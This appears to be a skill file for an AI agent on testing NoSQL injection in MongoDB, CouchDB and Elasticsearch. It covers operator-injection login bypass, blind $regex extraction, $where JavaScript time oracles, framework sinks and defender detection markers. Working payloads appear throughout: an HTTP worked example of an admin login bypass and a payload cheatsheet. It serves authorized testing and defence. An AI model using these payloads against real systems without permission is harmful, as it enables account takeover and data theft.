---
name: offensive-nosqli
description: NoSQL injection testing for document and key-value stores (MongoDB, CouchDB, Redis-backed query layers, Elasticsearch query DSL). Covers operator injection ($ne, $gt, $regex, $where, $in), authentication bypass via type confusion in JSON bodies, boolean- and time-based blind extraction, server-side JavaScript injection through $where and mapReduce, and syntax-error fingerprinting that distinguishes NoSQL back ends from SQL. Use this when a target accepts JSON or array-typed parameters, uses a document database, or when SQL injection payloads fail but the login or search still behaves oddly under type manipulation. Trigger terms: NoSQL injection, NoSQLi, MongoDB injection, operator injection, $where injection, JSON auth bypass, type juggling in queries.
---

# Offensive NoSQL Injection

NoSQL injection happens when attacker-controlled input is folded into a document-store query without being coerced to a safe type or neutralized. Unlike SQL injection you are rarely breaking out of a string — you are abusing the fact that JSON and many web frameworks let you smuggle **operators and non-string types** into a query object. A parameter the developer expected to be the string `"alice"` becomes `{"$ne": null}` or `{"$gt": ""}`, and the query logic changes underneath them. The canonical back end is MongoDB, but the same class covers CouchDB, Elasticsearch query DSL, and any key-value layer that builds queries from request structure.

## Quick Workflow

1. **Find structured sinks.** Any endpoint that takes JSON, accepts `param[$op]=...` query syntax, or reflects into a search/login/filter. Note where the body is JSON vs form-encoded — JSON makes type injection trivial.
2. **Fingerprint the back end.** Send syntax breakers and read the error/behavior shape (below). Confirm it is NoSQL, not SQL, before spending time on operator payloads.
3. **Test operator injection** on auth and filter parameters (`$ne`, `$gt`, `$regex`, `$in`).
4. **Escalate to blind extraction** with `$regex` boolean oracles, or time-based `$where` sleeps where server-side JS is enabled.
5. **Probe for server-side JavaScript** (`$where`, `mapReduce`, `$accumulator`) — this is the RCE-adjacent ceiling.
6. **Record the exact typed payload** that changed behavior; the fix (type enforcement) and the detection both key off type, not characters.

## Operator Injection and Auth Bypass

The highest-value test is a login or lookup that compares a user-supplied value. If the comparison is `{user: input, pass: input}` and the framework lets `input` be an object, you replace equality with an always-true operator.

```json
// Original intended body
{"username": "admin", "password": "p@ss"}

// Injected: "password is not equal to null" → matches the stored hash regardless
{"username": "admin", "password": {"$ne": null}}

// "password greater than empty string" → same effect
{"username": "admin", "password": {"$gt": ""}}

// Pull the first user when username is unknown
{"username": {"$ne": null}, "password": {"$ne": null}}
```

Form-encoded apps that parse bracket syntax into nested objects are injectable without a JSON body:

```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&password[$ne]=null
```

## Blind Extraction with $regex

When you can only see a boolean signal (login works / fails, result present / absent), `$regex` turns the password or a secret field into an oracle you walk character by character.

```json
{"username": "admin", "password": {"$regex": "^a"}}   // true if the hash/value starts with 'a'
{"username": "admin", "password": {"$regex": "^ab"}}  // extend on each hit
```

Anchor with `^`, confirm length with `{"$regex": "^.{32}$"}`, and script the walk. For URL contexts, remember to URL-encode `$`, `{`, `}`.

## Server-Side JavaScript ($where)

If the application exposes `$where`, `mapReduce`, group, or `$accumulator`, you can inject JavaScript evaluated by the database — the most serious outcome, and a time-based oracle even when nothing reflects.

```json
{"$where": "this.password.match(/^a/) && sleep(5000)"}   // time oracle
{"$where": "return true"}                                  // always-true filter
```

`$where` with `sleep()` gives a blind time channel; treat any `$where` reachability as high severity and flag it for manual review rather than hammering it.

## Back-End Fingerprinting (NoSQL vs SQL)

Before committing to operator payloads, confirm the store. Inject structural breakers and classify the response:

```
'            "            \            ;            {            }
[]{}();      '"`{{\        {"$gt": ""}
```

- A JSON/BSON parse error, a `MongoError`, a 500 that changes only when braces/quotes are unbalanced, or behavior that flips on **typed** input (object vs string) ⇒ NoSQL.
- A classic DB error string (`SQL syntax`, `ORA-`, `PG::`) ⇒ this is the wrong skill; use `offensive-sqli`.

## Framework-Specific Sinks

The injectable pattern is "request structure reaches the query object." Where that happens differs by stack:

- **Node / Express + Mongoose:** `User.findOne(req.body)` or `Model.find({ user: req.query.user })` — passing the parsed body/query straight in lets objects through. Express's default `qs` parser turns `user[$ne]=x` into `{user:{$ne:'x'}}` with no JSON needed. `$where`/`mapReduce` are reachable if the app builds them from input.
- **PHP + MongoDB driver:** `?user[$ne]=1` is parsed into a PHP array `['$ne'=>1]` and passed to `->find()`; classic because PHP auto-arrays bracket params.
- **Python / PyMongo + Flask/Django:** `collection.find({"user": request.json["user"]})` — injectable when the JSON value is an object; safer when values are cast to `str` first.
- **Java / Spring Data MongoDB:** `@Query` with string concatenation, or building `Criteria`/`Document` from a request map.
- **CouchDB / Mango, Elasticsearch Query DSL:** JSON query bodies where a user-controlled field is merged into the DSL (`bool`/`script` clauses); Elasticsearch `script` fields echo the `painless`/JS story of `$where`.

## Worked Example

Target: a MongoDB-backed login at `POST /api/login` that runs `users.findOne(req.body)` (Express + Mongoose, `qs` body parser).

Baseline (normal failure):

```http
POST /api/login HTTP/1.1
Host: target.example
Content-Type: application/json

{"username":"admin","password":"wrong"}
```
```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json

{"error":"invalid credentials"}
```

Inject an always-true operator on `password` for a known user:

```http
POST /api/login HTTP/1.1
Host: target.example
Content-Type: application/json

{"username":"admin","password":{"$ne":null}}
```
```http
HTTP/1.1 200 OK
Set-Cookie: session=eyJhbGci...; Path=/; HttpOnly
Content-Type: application/json

{"id":1,"username":"admin","role":"admin"}
```

The `{"$ne":null}` makes the password clause "not equal to null," which the stored hash satisfies, so `findOne` returns the admin document and the server issues a session — authentication bypassed without knowing the password. Record the typed payload and the authenticated response as evidence; do not reuse the session beyond proving the bypass.

## Detection / Defender View

This is where a passive request/response inspector earns its place — NoSQLi is strongly typed, so the request shape is a reliable signal even before any effect is observed.

**Request-side markers (attack-payload signal):**
- JSON bodies or `param[$op]` query strings containing Mongo operators: `$ne`, `$gt`, `$lt`, `$gte`, `$lte`, `$in`, `$nin`, `$regex`, `$where`, `$exists`, `$elemMatch`, `$all`, `$or`, `$and`.
- A parameter whose value type changed from string to **object or array** relative to the app's normal traffic (e.g. `password` arriving as `{...}`).
- `$where` / `mapReduce` / `$accumulator` with JavaScript-looking payloads (`sleep(`, `this.`, `function(`).

**Response-side markers (review-tier, effects only):**
- Driver/error strings: `MongoError`, `BSONError`, `CastError`, `E11000`, `couchdb`, `rejected`, `elasticsearch`/`search_phase_execution_exception`.
- An auth or filter endpoint returning success/records for a request whose credential field was an operator object — a strong "this behaved like a bypass" signal for human review (never auto-confirmed).

**Defender fix:** enforce types server-side (cast the field to string before querying), reject objects where scalars are expected, disable server-side JS (`--noscripting` / avoid `$where`), and use parameterized query builders rather than interpolating request structure.

## Engagement Cheatsheet

| Goal | Payload | Notes |
|---|---|---|
| Auth bypass (known user) | `{"password":{"$ne":null}}` | Classic; try `$gt:""` too |
| Auth bypass (unknown user) | `{"username":{"$ne":null},"password":{"$ne":null}}` | Returns first matching doc |
| Form-encoded injection | `password[$ne]=null` | Bracket-to-object parsing |
| Blind char extraction | `{"password":{"$regex":"^a"}}` | Anchor + extend per hit |
| Length check | `{"password":{"$regex":"^.{N}$"}}` | Confirm field length |
| Time oracle (JS enabled) | `{"$where":"sleep(5000)"}` | High severity; flag, don't flood |
| Fingerprint | `{"$gt":""}` vs `'` | Typed break ⇒ NoSQL |

## Key References

- OWASP WSTG — Testing for NoSQL Injection; OWASP Cheat Sheet Series.
- PortSwigger Web Security Academy — NoSQL injection.
- CWE-943: Improper Neutralization of Special Elements in Data Query Logic.
- MongoDB manual — query operators and `$where` / server-side JavaScript security notes.

---
*Contributed by [Nullifidian](https://github.com/Nullifidian).*
